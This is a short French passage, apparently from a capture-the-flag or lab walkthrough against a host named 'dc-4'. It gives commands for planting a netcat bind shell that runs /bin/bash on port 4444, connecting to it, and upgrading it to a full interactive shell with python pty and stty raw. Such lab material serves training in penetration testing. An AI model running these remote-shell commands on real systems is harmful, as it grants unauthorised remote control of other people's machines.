Injecter un netcat en prenant un port aléatoire entre 4400 et 5000 en espérant qu'il est libre.
````
nc -e /bin/bash -lvp 4444
````
Netcat va ouvrir un shell et offrir un accès à distance.
Se connecter au shell que vous venez d'ouvrir.
````
nc dc-4 4444
````
Upgradez votre nc vers un vrai shell.
```
python -c 'import pty; pty.spawn("/bin/bash")'
```
Maintenant, mettre la commande nc en arrière plan avec un control-Z, puis vous demandez à votre shell d'envoyer les codes des touches (raw) sans les convertir (la touche entrée enverra un \cM qui sera interprété par le bash distant et non pas \n qui génère un affichage exotique), et remettre nc en premier plan (foreground).
```
Ctrl-Z
stty raw -echo
fg
```

Le flag est le nom du compte sur lequel vous êtes connecté.
